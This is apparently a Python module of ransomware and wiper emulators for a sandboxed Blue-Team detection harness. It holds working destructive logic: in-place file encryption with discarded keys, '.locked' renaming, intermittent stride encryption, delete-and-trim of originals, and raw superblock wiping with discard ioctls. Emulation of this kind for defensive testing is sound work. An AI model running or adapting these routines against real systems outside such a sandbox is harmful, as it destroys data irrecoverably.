"""Live ext4/xfs/block ransomware and wiper emulators (black-box realism).

Every mutating call goes through io_ops with a verified Sandbox. Workloads are
bounded by max_files / max_pages_per_file so the Blue-Team harness can run the
full 1500-file SHA-256 scoring loop deterministically.
"""

from __future__ import annotations

import concurrent.futures
import os
from pathlib import Path
from typing import Any, Dict, List, Optional, Tuple

from . import io_ops, payload_codec as codec
from .safety_fence import SafetyFenceViolation, Sandbox

VICTIM_SUFFIXES = (
    ".db",
    ".sqlite",
    ".sqlite3",
    ".pdf",
    ".docx",
    ".xlsx",
    ".zip",
    ".png",
    ".vmdk",
    ".c",
    ".py",
    ".rs",
    ".json",
    ".csv",
)
DEFAULT_MAX_FILES = 24
DEFAULT_MAX_PAGES = 16


def _summary(name: str, meta: Dict[str, Any]) -> Dict[str, Any]:
    meta["workload"] = name
    meta["category"] = "destructive_fs"
    meta["ops_recorded"] = len(io_ops.get_ops())
    return meta


def _victims(sandbox: Sandbox, max_files: int) -> List[Path]:
    return io_ops.list_victim_files(sandbox, VICTIM_SUFFIXES)[:max_files]


def _cipher_page(old: bytes, scheme: str, nonce: int) -> bytes:
    stream = codec.CipherStream(
        scheme=scheme,
        key=os.urandom(32),
        nonce=nonce.to_bytes(12, "big"),
    )
    return stream.xor(old)


def _bounded_pages(path: Path, max_pages: int) -> int:
    return min(io_ops.file_pages(path), max_pages)


def _encrypt_single_file(
    sandbox: Sandbox,
    path: Path,
    scheme: str,
    nonce_base: int,
    max_pages: int,
    monitor: Optional[io_ops.GuardMonitor],
) -> int:
    count = _bounded_pages(path, max_pages)
    for page_idx in range(count):
        old = io_ops.read_page(sandbox, path, page_idx, monitor)
        new = _cipher_page(old, scheme, nonce_base + page_idx)
        io_ops.write_page(sandbox, path, page_idx, new, monitor)
    return count


def real_aes_ctr_fast_rmw(
    sandbox: Sandbox,
    monitor: Optional[io_ops.GuardMonitor] = None,
    *,
    max_files: int = DEFAULT_MAX_FILES,
    max_pages: int = DEFAULT_MAX_PAGES,
    workers: int = 4,
) -> Dict[str, Any]:
    """Multi-threaded AES-256-CTR / ChaCha20 in-place pread+pwrite encryptor."""
    victims = _victims(sandbox, max_files)
    schemes = list(codec.CIPHER_SCHEMES)
    renamed = 0

    def encrypt_item(item: Tuple[int, Path]) -> int:
        idx, path = item
        scheme = schemes[idx % len(schemes)]
        return _encrypt_single_file(
            sandbox, path, scheme, idx * 1000, max_pages, monitor
        )

    with concurrent.futures.ThreadPoolExecutor(max_workers=workers) as pool:
        counts = list(pool.map(encrypt_item, enumerate(victims)))
    total_pages = sum(counts)

    for path in victims:
        io_ops.rename_file(sandbox, path, path.with_name(path.name + ".locked"))
        renamed += 1

    return _summary(
        "real_aes_ctr_fast_rmw",
        {
            "victim_files": len(victims),
            "pages_encrypted": total_pages,
            "renamed_files": renamed,
            "cipher_schemes": list(codec.CIPHER_SCHEMES),
            "sync": "O_DIRECT+fdatasync per pwrite (POSIX guest)",
        },
    )


def real_intermittent_stride_encryptor(
    sandbox: Sandbox,
    monitor: Optional[io_ops.GuardMonitor] = None,
    *,
    max_files: int = DEFAULT_MAX_FILES,
    max_pages: int = DEFAULT_MAX_PAGES,
) -> Dict[str, Any]:
    """Encrypt every Nth 4KB page (N in 2/4/8/16) plus first/last 64KB of large files."""
    victims = _victims(sandbox, max_files)
    strides = (2, 4, 8, 16)
    touched: set[Tuple[str, int]] = set()
    written = 0

    for idx, path in enumerate(victims):
        count = _bounded_pages(path, max_pages)
        stride = strides[idx % len(strides)]
        targets = set(range(0, count, stride))

        is_container = path.suffix.lower() in (".vmdk", ".db", ".sqlite", ".sqlite3")
        if is_container and count >= 32:
            targets.update(range(min(16, count)))
            targets.update(range(max(0, count - 16), count))

        for page_idx in sorted(targets):
            key = (str(path), page_idx)
            if key in touched:
                continue
            touched.add(key)
            old = io_ops.read_page(sandbox, path, page_idx, monitor)
            new = _cipher_page(old, "aes256_ctr", idx * 10000 + page_idx)
            io_ops.write_page(sandbox, path, page_idx, new, monitor)
            written += 1

    return _summary(
        "real_intermittent_stride_encryptor",
        {
            "victim_files": len(victims),
            "pages_encrypted": written,
            "strides": list(strides),
            "large_container_first_last_64k": True,
        },
    )


def real_copy_delete_fstrim(
    sandbox: Sandbox,
    monitor: Optional[io_ops.GuardMonitor] = None,
    *,
    max_files: int = DEFAULT_MAX_FILES,
    max_pages: int = DEFAULT_MAX_PAGES,
) -> Dict[str, Any]:
    """Read plaintext -> write encrypted .locked copy -> unlink original -> FITRIM."""
    victims = _victims(sandbox, max_files)
    copied = 0
    unlinked = 0

    for idx, path in enumerate(victims):
        count = _bounded_pages(path, max_pages)
        dst = path.with_name(path.name + f".locked.{idx}")
        blob = bytearray()
        for page_idx in range(count):
            old = io_ops.read_page(sandbox, path, page_idx, monitor)
            blob += _cipher_page(old, "chacha20", idx * 10000 + page_idx)
        io_ops.create_file(sandbox, dst, bytes(blob), monitor)
        copied += 1
        io_ops.unlink_file(sandbox, path, monitor, num_pages=count)
        unlinked += 1

    trimmed = io_ops.fitrim(sandbox, sandbox.root, monitor)
    return _summary(
        "real_copy_delete_fstrim",
        {
            "victim_files": len(victims),
            "encrypted_copies": copied,
            "origins_unlinked": unlinked,
            "fitrim_issued": trimmed,
            "nvme_effect": "Deallocate of old extents requested via FITRIM",
        },
    )


def _wipe_raw_device(
    sandbox: Sandbox,
    metadata_lbas: Tuple[int, ...],
    csprng_pages: List[bytes],
    zero_page: bytes,
    monitor: Optional[io_ops.GuardMonitor],
) -> Tuple[int, List[str]]:
    raw_writes = 0
    ioctls: List[str] = []

    for idx, lba in enumerate(metadata_lbas):
        page = csprng_pages[idx % 4] if idx % 3 else zero_page
        try:
            io_ops.raw_write(sandbox, lba, page, monitor)
            raw_writes += 1
        except (OSError, SafetyFenceViolation):
            break

    for name in ("BLKDISCARD", "BLKZEROOUT"):
        try:
            if io_ops.raw_ioctl(sandbox, name, metadata_lbas[0], 8, monitor):
                ioctls.append(name)
        except (OSError, SafetyFenceViolation):
            continue

    return raw_writes, ioctls


def real_raw_block_and_mft_wiper(
    sandbox: Sandbox,
    monitor: Optional[io_ops.GuardMonitor] = None,
    *,
    metadata_lbas: Tuple[int, ...] = (0, 1, 2, 3, 4, 5, 6, 7, 8, 16, 32, 64),
) -> Dict[str, Any]:
    """Raw /dev/nvme0n1 superblock/journal/extent wipe + BLKDISCARD/BLKZEROOUT."""
    raw_ok = sandbox.raw_dev is not None
    csprng_pages = [codec.csprng_page() for _ in range(4)]
    zero_page = b"\x00" * codec.PAGE_BYTES

    if raw_ok:
        raw_writes, ioctls = _wipe_raw_device(
            sandbox, metadata_lbas, csprng_pages, zero_page, monitor
        )
    else:
        # Filesystem stand-in when no raw device was supplied to the harness.
        raw_writes = 0
        ioctls = []
        for idx, path in enumerate(_victims(sandbox, 8)):
            payload = csprng_pages[idx % 4] if idx % 3 else zero_page
            io_ops.write_page(sandbox, path, 0, payload, monitor)
            raw_writes += 1
        if io_ops.fitrim(sandbox, sandbox.root, monitor):
            ioctls.append("FITRIM")

    io_ops.emit_format_sanitize(monitor)
    return _summary(
        "real_raw_block_and_mft_wiper",
        {
            "raw_dev_verified": raw_ok,
            "raw_pages_written": raw_writes,
            "destructive_ioctls": ioctls,
            "format_sanitize_emitted": True,
            "targets": list(metadata_lbas),
        },
    )


WORKLOADS = {
    "real_aes_ctr_fast_rmw": real_aes_ctr_fast_rmw,
    "real_intermittent_stride_encryptor": real_intermittent_stride_encryptor,
    "real_copy_delete_fstrim": real_copy_delete_fstrim,
    "real_raw_block_and_mft_wiper": real_raw_block_and_mft_wiper,
}
